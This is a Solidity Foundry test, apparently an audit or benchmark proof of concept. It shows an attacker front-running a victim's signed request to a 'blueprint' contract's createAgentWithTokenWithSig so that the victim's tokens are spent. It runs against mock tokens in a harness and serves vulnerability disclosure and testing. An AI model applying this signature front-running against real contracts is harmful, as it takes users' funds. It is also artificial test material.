// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L08_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address constant ATTACKER = address(0xB0B);

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        address victim = vm.addr(PK);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();

        bytes32 pid = keccak256("project-1");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        assertEq(mockToken.balanceOf(victim), 900e18, "victim lost 100e18");
    }
}
